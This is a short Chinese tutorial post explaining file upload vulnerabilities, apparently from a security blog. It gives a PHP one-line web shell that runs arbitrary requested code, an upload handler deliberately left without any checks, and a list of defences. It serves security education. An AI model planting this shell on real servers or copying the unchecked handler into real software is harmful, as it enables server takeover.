---
title: "文件上传漏洞基本漏洞原理"
date: 2026-12-08
draft: false
categories: ["web"]
---

## 文件上传漏洞（File Upload Vulnerability）

**文件上传漏洞，就是网站在接收用户上传文件时，没有做好安全检查，导致攻击者可以上传不符合网站预期的文件，甚至可能上传具有恶意功能的文件，从而影响服务器安全。**

例如：

一个网站有头像上传功能，正常情况下只允许用户上传 JPG、PNG 图片。

但是，由于网站的文件上传安全机制存在缺陷，攻击者可能上传其他类型的文件。如果服务器错误地将上传文件当作程序执行，就可能造成严重的安全问题。

- 用户上传一个可执行的脚本文件，获得了执行服务器端命令的能力

- getshell最为常用、直接的方式
- “文件上传”本身是一个正常的业务需求，问题在于如何安全的上传

### 触发条件

- 用户能够从web网页访问到被上传的文件（直接或间接）
- 上传的文件被web容器解析执行
- 用户上传的文件通常不能被网站程序压缩、修改内容

### 直接上传一句话（一句话木马）

```php
<?php @eval($_REQUEST['C']);?>
```

很多上传点依赖于对访问上传页面的访问权限控制

一旦上传页面暴露，直接就可以getshell

```php
<?php
if(is_uploaded_file($_FILES['myfile']['tmp_name']))
{
    $uploaded_file=$_FILES['myfile']['tmp_name'];
    $file_true_name=$_FILES['myfile']['name'];
    if(move_uploaded_file($uploaded_file,$file_true_name))
    {
        echo $_FILES['myfile']['name']."上传成功";
    }
    else
    {
        echo "上传失败";
    }
}
else
{
    echo "上传失败";
}

```

### 防御文件上传

- 客户端 javascript 校验 (通常校验扩展名)
- 检查文件扩展名
- 检查 MIME 类型
- 随机文件名
- 隐藏路径
- 重写内容 (影响效率) imagecreatefromjpeg...
- 检查内容是否合法
